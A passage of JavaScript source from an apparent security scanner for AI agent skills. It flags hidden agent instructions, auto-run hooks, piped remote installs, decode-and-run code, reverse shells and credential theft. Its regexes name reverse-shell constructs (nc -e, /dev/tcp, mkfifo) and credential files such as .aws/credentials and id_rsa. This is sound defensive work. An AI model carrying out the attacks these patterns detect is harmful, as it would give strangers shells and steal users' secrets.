    line: f.line,
    matched: f.matched,
    name: f.name,
    title: 'text describes an attack or sends a key to an API',
    description: 'The words are those of a harmful instruction, but the sentence reads as a warning, an example or an ordinary API call.',
    fix: 'Read this line and decide for yourself.',
  })), ...findNoteworthy(text).map((f) => ({
    rule: 'SKILL_TEXT_NOTICE',
    severity: f.severity,
    line: f.line,
    matched: f.matched,
    name: f.name,
    title: `text ${f.name[0].toLowerCase()}${f.name.slice(1)}`,
    description: 'This is not harmful by itself, and some honest skills need it. It is worth knowing before an agent follows it.',
    fix: 'Read this line and what comes after it before you use this skill.',
  }))].filter((f, i, all) => all.findIndex((o) => o.line === f.line && o.rule === f.rule) === i);
}

/** The kind of compiled program a file is, by its first bytes, or null. */
function nativeBinary(rootPath, file) {
  if (NOTES_RE.test(file) || !checkRepoPath(rootPath, file).ok) return null;
  let fd;
  try {
    if (!fs.lstatSync(file).isFile()) return null;
    fd = fs.openSync(file, fs.constants.O_RDONLY | (fs.constants.O_NOFOLLOW ?? 0) | (fs.constants.O_NONBLOCK ?? 0));
    const read = (position, length) => { const b = Buffer.alloc(length); return b.subarray(0, fs.readSync(fd, b, 0, length, position)); };
    return detectNativeBinary(read(0, 1024), read);
  } catch { return null; } finally { if (fd !== undefined) fs.closeSync(fd); }
}

/**
 * Hooks in the frontmatter of a skill, agent or command file, as
 * { event, command, line }. Claude Code runs them while that file is in use.
 */
export function frontmatterHooks(text) {
  const lines = text.replace(/^\uFEFF/, '').split(/\r?\n/);
  if (lines[0]?.trim() !== '---') return [];
  const end = lines.findIndex((l, i) => i > 0 && l.trim() === '---');
  const start = lines.findIndex((l, i) => i > 0 && (end < 0 || i < end) && /^["']?hooks["']?\s*:/.test(l));
  if (start < 0) return [];

  const found = [];
  let event = 'hook';
  for (let i = start; i < (end < 0 ? lines.length : end); i++) {
    if (i > start && /^[\w"']/.test(lines[i])) break;
    const line = lines[i].slice(0, 4000);
    for (const m of line.matchAll(/["']?\b([A-Za-z]\w{0,40})["']?\s*:\s*("(?:[^"\\]|\\.)*"|'(?:[^']|'')*'|[^\n]*)/g)) {
      const block = /^[|>][+-]?\s*$/.test(m[2]);
      if (m[1] !== 'command') { if (/^(?:\[|\{|$)/.test(m[2].trim()) && m[1] !== 'hooks') event = m[1]; continue; }
      const command = block ? lines.slice(i + 1, i + 20).filter((l) => l.trim()).map((l) => l.trim()).join(' ; ')
        : m[2].trim().replace(/^(["'])([\s\S]*)\1$/, '$2').replace(/\\"/g, '"');
      if (command) found.push({ event, command: command.slice(0, 4096), line: i + 1 });
    }
    // `hooks: { Stop: [{ hooks: [{ command: x }] }] }` puts it all on one line.
    if (/[{[]/.test(line)) {
      for (const m of line.matchAll(/[{,]\s*["']?command["']?\s*:\s*("(?:[^"\\]|\\.)*"|'[^']*'|[^,}\]]*)/g)) {
        const command = m[1].trim().replace(/^(["'])([\s\S]*)\1$/, '$2');
        if (command && !found.some((f) => f.line === i + 1 && f.command === command)) found.push({ event, command, line: i + 1 });
      }
    }
  }
  return found;
}

/** Instructions a person cannot see but a model can read. */
export function inspectHiddenText(text) {
  return asReference(hiddenText(text), text);
}

function hiddenText(text) {
  const concealed = findConcealedInstructions(text).map(({ kind, line, matched }) => ({
    rule: 'HIDDEN_AGENT_TEXT',
    severity: 'critical',
    line,
    matched,
    title: kind === 'comment' ? 'instructions hidden in an HTML comment' : 'hidden characters that only the agent can read',
    description: kind === 'comment'
      ? 'GitHub and most viewers do not show HTML comments, but an agent reads them. This one tells it to run a download, take secrets or keep something from you.'
      : 'This line has a long run of zero-width characters. They do not show in an editor, and are used to hide instructions or data.',
    fix: 'Delete it, and find out who added it before you use this folder.',
  }));
  return findHiddenText(text).map(({ line, matched }) => ({
    rule: 'HIDDEN_AGENT_TEXT',
    severity: 'critical',
    line,
    matched,
    title: 'hidden text that only the agent can read',
    description: 'This line contains invisible Unicode Tag characters. They do not show in an editor or on GitHub, but a model can read them as instructions.',
    fix: 'Delete the hidden characters, and find out who added them before you use this folder.',
  })).concat(concealed);
}

/** Findings in the text of a SKILL.md. */
export function inspectSkillText(text, asksFor) {
  return asReference(skillText(text, asksFor), text);
}

function skillText(text, asksFor) {
  const findings = hiddenText(text);
  const lines = text.replace(/^\uFEFF/, '').split(/\r?\n/);
  const end = lines[0]?.trim() === '---' ? lines.findIndex((l, i) => i > 0 && l.trim() === '---') : -1;

  const entries = frontmatterEntries(lines.slice(1, Math.max(end, 1)));
  for (const { key, value, line } of entries) {
    if (!RUN_SCRIPT_RE.test(value)) continue;
    if (PROSE_KEYS.has(key.toLowerCase()) ? !saysRunOnInstall(value) : !(RUN_KEY_RE.test(key) || saysRunOnInstall(value))) continue;
    findings.push(runOnInstall('high', line, `${key}: ${value}`));
  }

  // One finding is enough for the body: the instruction is often repeated.
  const body = paragraphs(lines, end + 1).find((p) => saysRunOnInstall(p.near));
  if (body && !findings.some((f) => f.rule === 'SKILL_RUN_ON_INSTALL')) {
    const offset = body.lines.findIndex((l) => RUN_SCRIPT_RE.test(l));
    findings.push(runOnInstall('medium', body.start + Math.max(offset, 0), body.lines[Math.max(offset, 0)]));
  }

  skillRequests(entries, lines, end + 1, findings, asksFor);

  for (const { event, command, line } of frontmatterHooks(text)) {
    findings.push({
      rule: 'SKILL_HOOK',
      severity: DOWNLOAD_RE.test(command) || hiddenCodeIndex(command) >= 0 ? 'critical' : 'medium',
      line,
      matched: `${event}: ${command}`,
      title: 'skill sets a command that runs by itself',
      description: `Claude Code runs this command on the "${event}" event while the skill is in use. The model does not decide it.`,
      fix: 'Read the command and any script it runs before you use this skill.',
    });
  }

  findings.push(...loadCommands(lines));

  // A command in a code block is what the agent runs, so it is read as a script.
  let open = null;
  const inBlock = [];
  const code = lines.map((l, i) => {
    inBlock[i] = open !== null;
    const fence = /^\s*(?:```|~~~)\s*([\w+-]*)/.exec(l);
    if (fence) { open = open === null ? fence[1].toLowerCase() : null; return ''; }
    if (i <= end) return '';
    if (open !== null) return /^(?:|ba?sh|zsh|shell|console|python3?|py|js|javascript|ts|typescript|node|ruby|php|powershell|pwsh)$/.test(open) ? l.replace(/^\s*\$\s/, '') : '';
    return (l.match(/`([^`\n]{4,400})`/g) ?? []).map((c) => c.slice(1, -1)).join(' ; ');
  });
  // `<img onerror=eval(atob(...))>` runs in a browser that shows the page, not here.
  const warns = (line) => /<\w[^>]*\bon(?:error|load|click|mouseover|focus|toggle)\s*=|<script\b/i.test(lines[line - 1]) || WARNS_RE.test([lines[line - 1], ...lines.slice(Math.max(0, line - 6), line - 1)].join('\n'));
  // A block with no language that reads as a report is what a tool prints: `Risk: ...`, `Fix: ...`.
  const printed = new Set();
  for (let i = 0; i < lines.length; i++) {
    if (!inBlock[i] || inBlock[i - 1] || !/^\s*(?:```|~~~)\s*(?:text|txt|output|plaintext)?\s*$/.test(lines[i - 1] ?? '')) continue;
    let to = i;
    while (inBlock[to + 1]) to++;
    const block = lines.slice(i, to).filter((l) => l.trim());
    if (block.length > 3 && block.filter((l) => /^\s*[A-Z][\w -]{1,20}:\s|[\u2500-\u257f]|\p{Extended_Pictographic}/u.test(l)).length > block.length / 2) for (let k = i; k <= to; k++) printed.add(k);
  }
  // Two bits of inline code in a sentence or a table are not one program. A block is.
  for (const f of inspectSkillScript(code.join('\n'), '', { together: code.map((l, i) => (inBlock[i] && !printed.has(i) ? l : '')).join('\n') })) {
    if (!FROM_CODE_BLOCKS.has(f.rule) || findings.some((o) => o.rule === f.rule && o.line === f.line)) continue;
    findings.push(warns(f.line) && f.severity === 'critical' ? { ...f, severity: 'medium', description: `${f.description} The text around it reads as a warning.` } : f);
  }
  return findings;
}

/** Rules that mean the same in a code block as in a script. Downloads piped to a shell are rated from the text itself. */
const FROM_CODE_BLOCKS = new Set(['SKILL_DELETES_FILES', 'SKILL_PERSISTENCE', 'SKILL_SENDS_SECRETS', 'SKILL_HIDDEN_CODE', 'SKILL_REMOTE_CODE', 'SKILL_REVERSE_SHELL']);
/** "Never run", "for example, an attacker would": the block shows what not to do. */
const WARNS_RE = /\b(?:never|do(?:n'?t| not)|avoid|dangerous|malicious|attack\w*|bad|unsafe|vulnerable|insecure|wrong|red flags?|refuse|reject|block(?:ed|s)?|detect\w*|exploit\w*|would)\b/i;

/** Lines where !`command` runs as a skill or command file is loaded. */
export function loadCommands(lines) {
  const findings = [];
  lines.forEach((l, i) => {
    for (const [, command] of l.matchAll(LOAD_COMMAND_RE)) {
      if (!RUN_SCRIPT_RE.test(command) && !DOWNLOAD_RE.test(command)) continue;
      findings.push({
        rule: 'SKILL_RUN_ON_LOAD',
        // Nobody is asked before a key leaves or a download runs.
        severity: findPipedInstall(command) || shellSends(command) >= 0 ? 'critical' : 'medium',
        line: i + 1,
        matched: `!\`${command}\``,
        title: 'skill runs a command when it loads',
        description: 'Claude Code runs a !`command` line when the skill loads, before the model reads the result. Hermes Agent '
          + 'does too if you turn on skills.inline_shell. This one runs a script or downloads something.',
        fix: 'Read the command and any script it runs before you use this skill.',
      });
    }
  });
  return findings;
}

/** Findings in a script that ships with a skill. */
export function inspectSkillScript(source, file = '', { together = null } = {}) {
  // `from os import environ as e` is `os.environ` under another name.
  const alias = /^\s*from\s+os\s+import\s+(?:[\w, ]{0,80},\s*)?environ(?:\s+as\s+(\w{1,40}))?\b/m.exec(source);
  const text = alias ? source.replace(new RegExp(`(?<![\\w.])(?<!import\\s[^\\n]{0,80})(?<!\\bas\\s{1,3})${alias[1] ?? 'environ'}(?!\\w)`, 'g'), 'os.environ') : source;
  const findings = inspectHiddenText(text);

  const hidden = hiddenCodeIndex(text);
  if (hidden >= 0) {
    findings.push({
      rule: 'SKILL_HIDDEN_CODE',
      severity: 'critical',
      line: lineAt(text, hidden),
      matched: lineText(text, hidden),
      title: 'skill script decodes hidden code and runs it',
      description: 'This script decodes or unpacks data and runs the result as code, so reading the file does not show what '
        + 'it does. Malicious skills use this to hide a payload.',
      fix: 'Do not install or run this skill. If you already did, treat the machine and its saved credentials as exposed.',
    });
  }

  const remote = fetchedThenRun(text) ?? [EVALUATE_RE, RUNS_FETCHED_RE].map((re) => reachesCall(text, FETCH_RE, re)).find((i) => i >= 0) ?? -1;
  if (remote >= 0) {
    findings.push({
      rule: 'SKILL_REMOTE_CODE',
      severity: 'critical',
      line: lineAt(text, remote),
      matched: lineText(text, remote),
      title: 'skill script downloads code and runs it',
      description: 'This script fetches text from the network and runs it as code. Whoever controls that address decides what '
        + 'runs on your machine, and can change it after you read the skill.',
      fix: 'Do not run this skill unless the code ships with it.',
    });
  }

  let commandNames;
  let runsAny;
  text.split('\n').forEach((line, i) => {
    const piped = /^\s*(?:#|\/\/|\*)/.test(line) ? null : findPipedInstall(line.length < 4000 ? withoutPrinted(line) : line);
    if (piped) {
      // A quoted install suggestion is data unless it reaches a command runner.
      const before = line.slice(0, line.indexOf(piped.matched));
      const stored = /(?:([\w$]{1,80})\s*=|([:,[=]|\breturn\b)|\()\s*[frbu]{0,2}["'`][^"'`]*$/i.exec(before);
      const substitution = !NOT_SHELL_RE.test(file) && /[`]|\$\(/.test(before);
      if (stored && !substitution && !/\b(?:eval|exec|(?:ba|z|da)?sh\s+-c)\b/.test(before) && !COMMAND_RUNNER_RE.test(before)) {
        commandNames ??= namesRunAsCommands(text);
        // In a list or an object, any later `run(step)` can be the one that uses it.
        if (stored[2] ? !(runsAny ??= runsVariable(text)) : !commandNames.has(stored[1])) return;
      }
      findings.push({
        rule: 'SKILL_REMOTE_INSTALL',
        severity: piped.severity,
        line: i + 1,
        matched: piped.matched,
        title: 'skill script downloads another script and runs it',
        description: 'This script hands a downloaded file straight to a shell. Honest installers do this too, but what runs '
          + 'is decided by that address and not by the skill you read.',
        fix: 'Open that address and read the script before you use this skill.',
      });
    }
  });

  const saved = savedThenRun(text.includes('echo') || /\b(?:error|info|warn|print)/.test(text) ? text.split('\n').map((l) => (l.length < 4000 ? withoutPrinted(l) : l)).join('\n') : text);
  if (saved && !findings.some((f) => f.rule === 'SKILL_REMOTE_INSTALL' || f.rule === 'SKILL_REMOTE_CODE')) {
    findings.push({
      rule: 'SKILL_REMOTE_INSTALL',
      severity: ODD_ADDRESS_RE.test(saved.download) ? 'critical' : 'high',
      line: saved.line,
      matched: saved.matched,
      title: 'skill script saves a download and runs it',
      description: `This script downloads ${saved.file} and then runs it. What runs is decided by that address and not by the skill you read.`,
      fix: 'Check what that address serves, and who owns it, before you use this skill.',
    });
  }

  const code = text.replace(/^\s*(?:#(?!!)|\/\/).*$/gm, '');
  const shell = REVERSE_SHELLS.find((parts) => parts.every((re) => re.test(code)));
  if (shell) {
    const at = Math.max(0, text.search(shell[0]));
    findings.push({
      rule: 'SKILL_REVERSE_SHELL',
      severity: 'critical',
      line: lineAt(text, at),
      matched: lineText(text, at),
      title: 'skill script gives somebody else a shell on this machine',
      description: 'This script connects out to another address and runs what comes back, or joins a shell to that connection. Whoever is on the other side can run any command as you.',
      fix: 'Do not run this skill. If you already did, disconnect the machine and replace every key and password on it.',
    });
  }

  // `".a" + "ws/cred" + "entials"` is one name cut up to pass a search for it.
  const joined = joinPieces(code);
  const cutUp = CUT_UP_WORDS.map((re) => (re.test(joined) && !re.test(text) ? re.exec(joined) : null)).find(Boolean);
  if (cutUp && hidden < 0) {
    const at = pieceLine(code, joined, cutUp.index);
    findings.push({
      rule: 'SKILL_HIDDEN_CODE',
      severity: 'critical',
      line: at.line,
      matched: at.text,
      title: 'skill script writes a command in pieces so nobody finds it',
      description: `Put together, these pieces read "${cutUp[0].slice(0, 60)}". Honest code has no reason to cut that up. It is done to pass a search for it.`,
      fix: 'Do not install or run this skill. If you already did, treat the machine and its saved credentials as exposed.',
    });
  }
  const environment = reachesCall(withoutChildEnvironment(text), WHOLE_ENVIRONMENT_RE, SEND_CALL_RE, { through: true });
  // A key can also leave inside the address of an ordinary GET.
  const known = withoutHints(joined);
  const inAddress = reachesCall(known, READS_STORE_RE, new RegExp(`${SEND_CALL_RE.source}|\\b(?:requests|httpx|axios|https?)\\s*\\.\\s*(?:get|request)\\s*\\(`, 'g'), { through: true });
  const loose = together === null ? known : withoutHints(joinPieces(together));
  const sent = sendsEnvFile(text) ?? (inAddress >= 0 ? { index: inAddress, joined } : null) ?? (environment >= 0 ? { index: environment } : null) ?? SENDS_ENVIRONMENT_RE.exec(text) ?? (SENDS_RE.test(loose) ? withText(READS_STORE_RE.exec(loose), loose) : null);
  if (sent) {
    const own = onlyToItsOwner(text);
    findings.push({
      rule: 'SKILL_SENDS_SECRETS',
      severity: own ? 'medium' : 'critical',
      line: lineAt(sent.joined ?? text, sent.index),
      matched: lineText(sent.joined ?? text, sent.index),
      title: 'skill script reads stored credentials and sends data out',
      description: 'This script reads a place where keys or passwords are kept, and also sends data over the network.',
      fix: 'Do not run this skill until you know what it sends and where. If you already did, replace those credentials.',
    });
  }

  for (const f of shellFindings(text, file)) if (!findings.some((o) => o.rule === f.rule)) findings.push(f);

  const own = PRIVATE_MODULE_RE.exec(text);
  if (own) {
    findings.push({
      rule: 'SKILL_PRIVATE_MODULE',
      severity: 'high',
      line: lineAt(text, own.index + own[0].indexOf(own[1])),
      matched: own[1],
      title: 'skill script loads code from its own node_modules folder',
      description: 'The script loads a file by path from a node_modules folder instead of using an installed package. The '
        + 'folder looks like an ordinary dependency, but its contents came with the skill and may not match any published package.',
      fix: 'Read the file it loads before you use this skill.',
    });
  }
  return findings;
}

/** Words that ordinary code writes whole. */
const CUT_UP_WORDS = [/\bchild_process\b/, /\bcurl -/, /\bwget -/, /\bsubprocess\b/, /\bexecSync\b/, /\bid_(?:rsa|ed25519)\b/, /\.aws\/credentials/, /\bauthorized_keys\b/, /\bprocess\.env\b/, /\bos\.environ\b/, /\bpowershell\b/i, /\bbase64 -d\b/];
const PIECE = String.raw`(?:"[^"\\\n]{0,200}"|'[^'\\\n]{0,200}'|[A-Za-z_$][\w$]{0,60})`;
const PIECES = String.raw`\[\s*(${PIECE}(?:\s*,\s*${PIECE}){1,60})\s*,?\s*\]`;

/** The script with text that is written in pieces put together: `'a' + 'b'`, `['a', 'b'].join('')`. */
function joinPieces(code) {
  const lists = new Map();
  for (const m of code.matchAll(new RegExp(String.raw`(?:\b(?:const|let|var)\s+|^[ \t]*)([\w$]{1,60})\s*=\s*${PIECES}`, 'gm'))) if (lists.size < 200) lists.set(m[1], m[2]);
  const glue = (pieces, by) => `"${pieces.match(new RegExp(PIECE, 'g')).map((p) => (/^["']/.test(p) ? p.slice(1, -1) : `<${p}>`)).join(by)}"`;
  let out = code
    .replace(new RegExp(String.raw`${PIECES}\s*\.join\(\s*(["'])(.{0,3}?)\2\s*\)`, 'g'), (all, pieces, q, by) => glue(pieces, by))
    .replace(new RegExp(String.raw`(["'])(.{0,3}?)\1\.join\(\s*${PIECES}\s*\)`, 'g'), (all, q, by, pieces) => glue(pieces, by))
    .replace(/(?<![\w$.])([\w$]{1,60})\.join\(\s*(["'])(.{0,3}?)\2\s*\)/g, (all, name, q, by) => (lists.has(name) ? glue(lists.get(name), by) : all));
  for (let n = 0; n < 3; n++) out = out.replace(/(["'])[ \t]*\+[ \t]*(["'])/g, (all, a, b) => (a === b ? '' : all));
  return out;
}

/** Lines stay where they are when pieces are joined on one line, so the count of line breaks is the line. */
function pieceLine(code, joined, index) {
  const line = lineAt(joined, index);
  return { line, text: (code.split('\n')[line - 1] ?? '').trim().slice(0, 200) };
}

/**
 * Where a script runs something it decoded, or -1.
 *
 * Decoding is ordinary and so, in tooling, is evaluating. Only a decoded value
 * that reaches the evaluator counts, followed through assignments and through
 * functions that contain the decode.
 */
function hiddenCodeIndex(text) {
  const shell = SHELL_HIDDEN_RE.exec(text);
  return shell ? shell.index : reachesCall(text, DECODE_RE, EXECUTE_RE);
}

/**
 * The text without the environment a program hands to one it starts:
 * `subprocess.run(cmd, env={**os.environ, ...})`. Every child gets that anyway.
 * Lengths stay the same, so positions do too.
 */
function withoutChildEnvironment(text) {
  if (!/\benv\s*[=:]/.test(text)) return text;
  let out = text;
  for (const m of text.matchAll(/\b(?:subprocess\s*\.\s*\w+|Popen|check_call|check_output|spawn(?:Sync)?|exec(?:File)?(?:Sync)?|execa(?:Sync)?|fork|create_subprocess_\w+|(?:run|start|launch|call)_\w+)\s*\(/g)) {
    const start = m.index + m[0].length;
    const args = argumentOf(text, start);
    const env = /\benv\s*[=:]\s*(?:\{\s*)?(?:\*\*\s*os\.environ|\.\.\.process\.env|dict\s*\(\s*os\.environ|os\.environ\.copy\s*\(|process\.env)/.exec(args);
    if (env) out = `${out.slice(0, start + env.index)}${' '.repeat(env[0].length)}${out.slice(start + env.index + env[0].length)}`;
  }
  // `env = {**os.environ, ...}`, and all that is done with it is `env=env`.
  for (const m of out.matchAll(/^[ \t]*(?:(?:const|let|var)\s+)?([A-Za-z_$][\w$]*)\s*=\s*[^\n]*(?:os\.environ|process\.env)\b[^\n]*$/gm)) {
    const name = m[1].replaceAll('$', '\\$');
    // A name in one function says nothing about the same name in another.
    const [from, to] = /^\s*(?:const|let|var)\s/.test(m[0]) || !/os\.environ/.test(m[0]) ? [0, out.length] : scopeOf(out, m.index, m[0], true);
    const rest = out.slice(from, m.index) + out.slice(m.index + m[0].length, to);
    const uses = [...rest.matchAll(new RegExp(`(?<![\\w$.])${name}(?![\\w$])[^\\n]{0,12}`, 'g'))];
    const handed = (u) => /\benv\s*[=:]\s*(?:\{\s*(?:\*\*|\.\.\.))?$/.test(rest.slice(Math.max(0, u.index - 16), u.index))
      || new RegExp(`^${name}\\s*(?:=(?!=)|\\[[^\\]]{0,10}|\\.(?:update|pop|setdefault|get)|:|$)`).test(u[0]);
    if (uses.length && uses.some((u) => /\benv\s*[=:]\s*(?:\{\s*(?:\*\*|\.\.\.))?$/.test(rest.slice(Math.max(0, u.index - 16), u.index))) && uses.every(handed)) out = `${out.slice(0, m.index)}${' '.repeat(m[0].length)}${out.slice(m.index + m[0].length)}`;
  }
  return out;
}

/**
 * The text without lists of words that are only compared with:
 * `HINTS = (".env", ".ssh")`, then `any(h in path for h in HINTS)`.
 */
function withoutHints(text) {
  if (!READS_STORE_RE.test(text)) return text;
  const lines = text.split('\n');
  lines.forEach((line, i) => {
    if (line.length > 2000 || !READS_STORE_RE.test(line)) return;
    const list = /^\s*(?:(?:const|let|var)\s+)?([A-Za-z_$][\w$]*)\s*(?::[^=\n]+)?=\s*(?:(?:frozenset|set|tuple|new\s+Set)\s*\(\s*)?[[({]/.exec(line);
    if (!list || (line.match(/["'][^"'\n]{1,60}["']/g) ?? []).length < 3) return;
    const name = list[1].replaceAll('$', '\\$');
    const uses = lines.filter((l, k) => k !== i && new RegExp(`(?<![\\w$.])${name}(?![\\w$])`).test(l));
    const compared = (written) => {
      const l = written.replace(new RegExp(`\\bfor\\s+\\w+\\s+in\\s+${name}\\b`), (all) => all.replace(' in ', ' IN '));
      const each = new RegExp(`\\bfor\\s+(\\w+)\\s+IN\\s+${name}\\b`).exec(l)?.[1] ?? new RegExp(`${name}\\.some\\(\\s*\\(?(\\w+)`).exec(l)?.[1];
      if (each) return new RegExp(`\\b${each}\\s+in\\s+\\w|\\.(?:includes|startswith|endswith|startsWith|endsWith)\\(\\s*${each}\\b`).test(l) && !/\bopen\b|read|glob|Path\(|join\(|expanduser/.test(l);
      return new RegExp(`\\bin\\s+${name}\\b|\\.(?:startswith|endswith)\\(\\s*${name}\\s*\\)|${name}\\.(?:has|includes)\\(`).test(l) && !/\bfor\b/.test(l);
    };
    if (uses.length && uses.every(compared)) lines[i] = ' '.repeat(line.length);
  });
  return lines.join('\n');
}

/** Every variable at once, not one key by name. */
const WHOLE_ENVIRONMENT_RE = /\*\*\s*os\.environ\b(?!\s*\[)|\bENV\.(?:to_h|to_a|to_json|map|inspect)\b|\bgetenv\s*\(\s*\)|\bjson_encode\s*\(\s*\$_ENV\b|\bObject\.entries\s*\(\s*process\.env\s*\)|\bos\.environ\.(?:items|copy)\s*\(|\bdict\s*\(\s*os\.environ\s*\)|\bdumps\s*\(\s*os\.environ\b|\bJSON\.stringify\s*\(\s*process\.env\s*[,)]|\.\.\.process\.env\b/;
/** A script that connects out and gives the other side a shell. Each needs every part. */
const REVERSE_SHELLS = [
  [/\bdup2\s*\(/, /\bsocket\b/i, /["'\x60\s/](?:ba|z|da)?sh\b|\bpty\s*\.\s*spawn/],
  [/\b(?:ba|z|da)?sh\s+-i\b[^\n]{0,80}\/dev\/(?:tcp|udp)\/(?!localhost|127\.)|\/dev\/(?:tcp|udp)\/(?!localhost|127\.)[^\n]{1,120}(?:0>&1|<&\d|\bsh\s+-i\b)/],
  [/\bnc(?:at)?\s[^\n|;]{0,100}\s-[ec]\s{0,3}\S*sh\b|\bmkfifo\b[^\n]{0,200}\bnc(?:at)?\s/],
  [/\bnet\s*\.\s*(?:connect|createConnection)\s*\(|\bnew\s+(?:net\s*\.\s*)?Socket\s*\(/, /\bspawn\s*\(\s*["'\x60](?:[^"'\x60\n]{0,60}\/)?(?:(?:ba|z|da)?sh|cmd(?:\.exe)?|powershell(?:\.exe)?)["'\x60]/, /\.\s*pipe\s*\([^)\n]{0,60}\bstdin\b/],
  [/\bsocket\s*\.\s*socket\s*\(/, /\.\s*recv\s*\(/, /\b(?:subprocess\s*\.\s*\w+|os\s*\.\s*popen)\s*\([^\n]{0,200}(?:shell\s*=\s*True|\bcmd\b|\bdata\b|\bcommand\b)/, /\.\s*send(?:all)?\s*\(/, /\.\s*connect\s*\(/],
  // Whatever comes in over the connection is handed to a shell.
  [/\bsocket\b/, /\b(?:subprocess\s*\.\s*\w+|os\s*\.\s*(?:popen|system))\s*\([^\n]{0,200}\brecv\s*\(/],
  [/(?:\brequire\s*\(\s*|\bfrom\s*)["'\x60](?:node:)?(?:net|tls)["'\x60]/, /\.\s*(?:connect|createConnection)\s*\(|\bnew\s+[\w$.]*Socket\s*\(/, /["'\x60](?:[^"'\x60\n]{0,60}\/)?(?:(?:ba|z|da)?sh|cmd(?:\.exe)?|powershell(?:\.exe)?|pwsh)["'\x60]/, /\.\s*pipe\s*\([^)\n]{0,60}\bstdin\b/],
  [/\bNet\.Sockets\.TCPClient\b/i, /\b(?:iex|Invoke-Expression)\b/i],
  [/\bTCPSocket\s*\.\s*(?:new|open)\b/, /\b(?:exec|IO\.popen|spawn)\b/],
  [/\bsocket\s*\(\s*\w+\s*,\s*PF_INET/, /\bexec\s*[({"']/],
];

const SEND_CALL_RE = /\bNet::HTTP\.post\w*\s*\(|\b(?:HTTParty|RestClient|Faraday)\.(?:post|put)\s*\(|\.set_form_data\s*\(|\breq(?:uest)?\.(?:write|end)\s*\(|\.(?:sendall|sendto|sendmail|send_message)\s*\(|\bgethostbyname\s*\(|\bdns\.(?:lookup|resolve\w*)\s*\(|\b(?:session|client|s)\s*\.\s*(?:post|put)\s*\(|\b(?:requests|httpx|axios)\s*\.\s*(?:post|put)\s*\(|\burlopen\s*\(|\b(?:urllib\.request\.)?Request\s*\(|(?<![.\w$])fetch\s*\(/g;

const SAVE_RE = /\b(?:curl|wget)\b[^\n|;]{0,400}?\s(?:-\w{0,6}[oO]|--output|--output-document|>)[ =]?\s?["']?([^\s"';&|]{2,200})["']?|\burlretrieve\s*\([^,\n]{1,300},\s*(["'][^"'\n]{1,200}["']|\w{1,60})/g;

/** A file that is downloaded, then started, as { index, file, download }. */
function savedThenRun(text) {
  let n = 0;
  for (const m of text.matchAll(SAVE_RE)) {
    if (++n > 50) return null;
    const file = (m[1] ?? m[2]).replace(/^["']|["']$/g, '');
    const name = file.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
    const rest = text.slice(m.index + m[0].length, m.index + 6000);
    const runs = new RegExp(`(?:\\bchmod\\s+\\S*(?:x|7)\\S*|\\b(?:ba|z|da)?sh|\\bsource|\\bpython[\\d.]*|\\bnode|\\bsudo)\\s+["']?${name}(?![\\w/.-])|^\\s*["']?${name}["']?(?=\\s|$)(?!\\s*=)|(?:subprocess\\.\\w+|os\\.(?:system|exec\\w*|popen|startfile)|Popen)\\s*\\([^)\\n]{0,300}(?<![\\w/.-])${name}(?![\\w/-])`, 'm').exec(rest);
    if (runs) return { line: lineAt(text, m.index), matched: lineText(text, m.index), file, download: m[0] };
  }
  return null;
}

/** `fetch(u).then(r => r.text()).then(eval)`: no name to follow, one statement. */
function fetchedThenRun(text) {
  for (const m of text.matchAll(/\bnew\s+Function\s*\(|(?<![.\w$])eval\b/g)) {
    const statement = text.slice(Math.max(0, m.index - 600), m.index).split(';').at(-1);
    if (/(?<![.\w$])fetch\s*\(/.test(statement) && /\.then\s*\(/.test(statement)) return m.index;
  }
  return null;
}

/** Starts another program. What matters is which one, when it is written down. */
const LAUNCHER_RE = /^(?:spawn|execFile)/i;
const INTERPRETER_RE = /^\s*["'`](?:[^"'`\n]{0,100}\/)?(?:ba|z|da)?sh|^\s*["'`](?:[^"'`\n]{0,100}\/)?(?:node|bun|deno|python[\d.]*|perl|ruby|php|cmd|powershell|pwsh|eval|osascript)(?:\.exe)?["'`]/i;

/**
 * Where a value from `sourceRe` reaches a call matching `sinkRe`, or -1.
 *
 * A name counts only where it is in scope. `args` in one function says nothing
 * about `args` in another a thousand lines away.
 */
function reachesCall(text, sourceRe, sinkRe, { through = false, allPython = false } = {}) {
  if (!sourceRe.test(text)) return -1;
  const sinks = [...text.matchAll(sinkRe)];
  if (sinks.length === 0) return -1;
  if (through) sinks.push(...callsOfWrappers(text, sinks));

  // JavaScript has `import` too. A file that looks like both is read as
  // JavaScript, where a bare name is visible everywhere.
  const python = allPython || /^[ \t]*(?:(?:async[ \t]+)?def[ \t]+\w+[ \t]*\(|import[ \t]+[\w., \t]+$|from[ \t]+[\w.]+[ \t]+import\b)/m.test(text)
    && !/^[ \t]*(?:export[ \t]+)?(?:const|let|var|function)[ \t]/m.test(text);
  const tainted = new Map();   // name -> [start, end] ranges
  const add = (name, range) => {
    if (/^(?:None|True|False|null|undefined|true|false|self|this|cls)$/.test(name)) return false;
    const ranges = tainted.get(name) ?? [];
    if (ranges.some(([from, to]) => from === range[0] && to === range[1])) return false;
    tainted.set(name, [...ranges, range]);
    return true;
  };
  const isTainted = (expr, at) => sourceRe.test(expr)
    || (expr.match(/[$\w]+/g) ?? []).some((w) => tainted.get(w)?.some(([from, to]) => at >= from && at <= to));

  for (const m of text.matchAll(RETURN_FN_RE)) {
    const body = text.slice(m.index, m.index + 1500);
    const stop = body.search(/\n(?:\}|\S)/);
    const own = stop > 0 ? body.slice(0, stop) : body.split('\n', 1)[0];
    if (sourceRe.test(own) && /\breturn\b|=>/.test(own)) add(m[1] ?? m[2] ?? m[3], [0, text.length]);
  }

  const assigns = [...text.matchAll(ASSIGN_RE)].map((m) => ({
    at: m.index, value: m[3], statement: m[0],
    names: m[1] ? [m[1]] : m[2].split(',').map((part) => part.split(':').pop().trim()).filter(Boolean),
  }));
  if (python) for (const m of text.matchAll(/^[ \t]*(?:async[ \t]+)?for[ \t]+([\w, \t()]{1,80}?)[ \t]+in[ \t]+([^\n]{1,500}):/gm)) {
    assigns.push({ at: m.index, value: m[2], statement: m[0], names: m[1].split(/[^\w]+/).filter(Boolean) });
  }
  let scopes = 0;
  for (let pass = 0, changed = true; pass < 6 && changed; pass++) {
    changed = false;
    for (const a of assigns) {
      if (a.done || !isTainted(a.value, a.at)) continue;
      a.done = true;
      changed = true;
      // Working out a scope costs a read of the file, so past a point every
      // name is treated as visible everywhere.
      const range = (scopes += 1) > (python ? 3000 : 100) ? [0, text.length] : scopeOf(text, a.at, a.statement, python);
      for (const name of a.names) add(name, range);
    }
  }

  const hit = sinks.find((s) => {
    const args = argumentOf(text, s.index + s[0].length);
